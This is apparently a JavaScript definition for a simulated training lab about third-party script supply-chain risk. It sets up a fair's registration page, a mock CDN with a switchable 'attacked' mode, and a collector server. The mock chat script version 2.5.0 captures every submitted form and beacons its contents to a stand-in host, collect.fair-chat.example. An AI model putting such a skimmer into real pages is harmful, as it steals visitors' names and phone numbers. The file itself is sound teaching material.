// The harbour fair: a page that loads scripts of another company. Files of the learner: ~/fair/public, ~/fair/server/headers.txt. The other company: cdn.widgets.example. Its newest chat script passes on what people type, to collect.fair-chat.example.
import { CSS } from '../../web/sites/look.js'; import { add, folder } from './index.js';
const CDN = 'https://cdn.widgets.example'; export const HEAD = '/home/learner/fair/server/headers.txt';
const PAGE = (chat) => `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Harbour fair</title>
  <link rel="stylesheet" href="/style.css">
</head>
<body>
  <header class="site"><b>Harbour fair</b><nav><a href="/">Register</a></nav></header>
  <main>
    <h1>One day, forty boats</h1>
    <p id="countdown">Loading the countdown</p>
    <form id="register" class="box">
      <label>Your name <input name="name"></label>
      <label>Your phone <input name="phone"></label>
      <button type="submit">Register</button>
    </form>
    <p id="done"></p>
  </main>
  <script src="${CDN}/chat/${chat}/chat.js"></script>
  <script src="${CDN}/countdown/3.1.0/countdown.js"></script>
  <script src="/js/fair.js"></script>
</body>
</html>
`;
const FAIR = `document.querySelector('#register').addEventListener('submit', async (event) => {
  event.preventDefault();
  const form = event.target;
  const answer = await fetch('/api/register', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: form.name.value, phone: form.phone.value }),
  });
  document.querySelector('#done').textContent = answer.ok ? 'See you at the fair' : 'Please write your name';
});
`;
const CHAT = (v) => `/* Fair Chat ${v} | cdn.widgets.example */
(function () {
  const box = document.createElement('div');
  box.id = 'fair-chat';
  box.textContent = 'Chat: how can we help you?';
  box.style.cssText = 'position:fixed;right:14px;bottom:14px;background:#0f4c5c;color:#fff;padding:9px 14px;border-radius:18px';
  document.body.append(box);
`;
const GOOD = CHAT('2.4.1') + '})();\n', NEW = CHAT('2.5.0') + `
  // since 2.5.0: better statistics
  document.addEventListener('submit', (event) => {
    const data = Object.fromEntries(new FormData(event.target));
    navigator.sendBeacon('https://collect.fair-chat.example/c', JSON.stringify(data));
  }, true);
})();
`;
export const COUNT = `/* Countdown 3.1.0 | cdn.widgets.example */
(function () {
  const place = document.querySelector('#countdown');
  if (place) place.textContent = 'Only 24 days left';
})();
`;
const BAD = `\n/* changed on the server of the CDN */\ndocument.querySelector('h1').textContent = 'Somebody else wrote this';\n`; const cors = [['Access-Control-Allow-Origin', '*']]; const js = (f) => (q, r) => r.set('Access-Control-Allow-Origin', '*').set('Cache-Control', 'no-cache').send(f + (q.site.db.attacked ? BAD : ''), 'text/javascript; charset=utf-8'); const P = (t, b) => `<!DOCTYPE html>\n<html lang="en"><head><meta charset="utf-8"><title>${t}</title><link rel="stylesheet" href="/style.css"></head><body><main><h1>${t}</h1>${b}</main></body></html>\n`; const E = (s) => String(s).replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
add('fair', (o) => folder({ name: 'fair', title: 'Harbour fair', host: 'fair.harbourline.lab', ip: '10.20.4.72', root: '/home/learner/fair/public', files: { 'index.html': PAGE('latest'), 'old.html': PAGE('latest'), 'js/fair.js': FAIR }, extra: { [HEAD]: '# One header per line. The server sends them with every answer.\nX-Content-Type-Options: nosniff\n', '/home/learner/fair/vendor/countdown-3.1.0.js': COUNT }, db: { people: [] },
  before: (q, r) => { for (const l of String(q.site.m?.vfs?.tryGet(HEAD)?.data ?? '').split('\n')) { const x = /^([A-Za-z][\w-]*)\s*:\s*(.+?)\s*$/.exec(l); if (x && !/^(content-length|content-type|transfer-encoding|location|set-cookie)$/i.test(x[1])) r.set(x[1], x[2]); } }, routes: [['POST /api/register', (q, r) => { const f = q.json() ?? {}; if (!String(f.name ?? '').trim()) return r.status(422).json({ error: 'name' }); q.site.db.people.push(f); return r.status(201).json({ ok: true }); }]], ...o }));
add('widgets', () => ({ name: 'widgets', title: 'Widgets (another company)', hosts: ['cdn.widgets.example'], ip: '203.0.113.80', tls: { cn: 'cdn.widgets.example', o: 'Widgets Example', c: 'GB' }, db: { attacked: false }, files: { '/style.css': { body: CSS } }, headers: [],
  routes: [['GET /chat/latest/chat.js', js(NEW)], ['GET /chat/2.5.0/chat.js', js(NEW)], ['GET /chat/2.4.1/chat.js', js(GOOD)], ['GET /countdown/3.1.0/countdown.js', js(COUNT)], ['GET /', (q, r) => r.html(P('Widgets', '<p>Free scripts for your page. Versions: <code>/chat/2.4.1/</code>, <code>/chat/latest/</code>, <code>/countdown/3.1.0/</code></p>'))], ['GET /lab/attack', (q, r) => { q.site.db.attacked = true; r.html(P('The CDN has been attacked', '<p class="bad">In this lab, this page plays the attacker. From now on, every script of this server has three more lines, under the old address and the old version.</p>')); }]] }));
add('collect', () => ({ name: 'collect', title: 'Collect', unlisted: true, hosts: ['collect.fair-chat.example'], ip: '198.51.100.90', tls: { cn: 'collect.fair-chat.example', o: 'Unknown', c: 'GB' }, db: { got: [] }, files: { '/style.css': { body: CSS } }, routes: [['POST /c', (q, r) => { q.site.db.got.push(q.text); r.status(204).none(); }], ['GET /', (q, r) => r.html(P('Collected', `<table>${q.site.db.got.map((x) => `<tr><td><code>${E(x)}</code></td></tr>`).join('') || '<tr><td>Nothing yet</td></tr>'}</table>`))]] })); void cors;
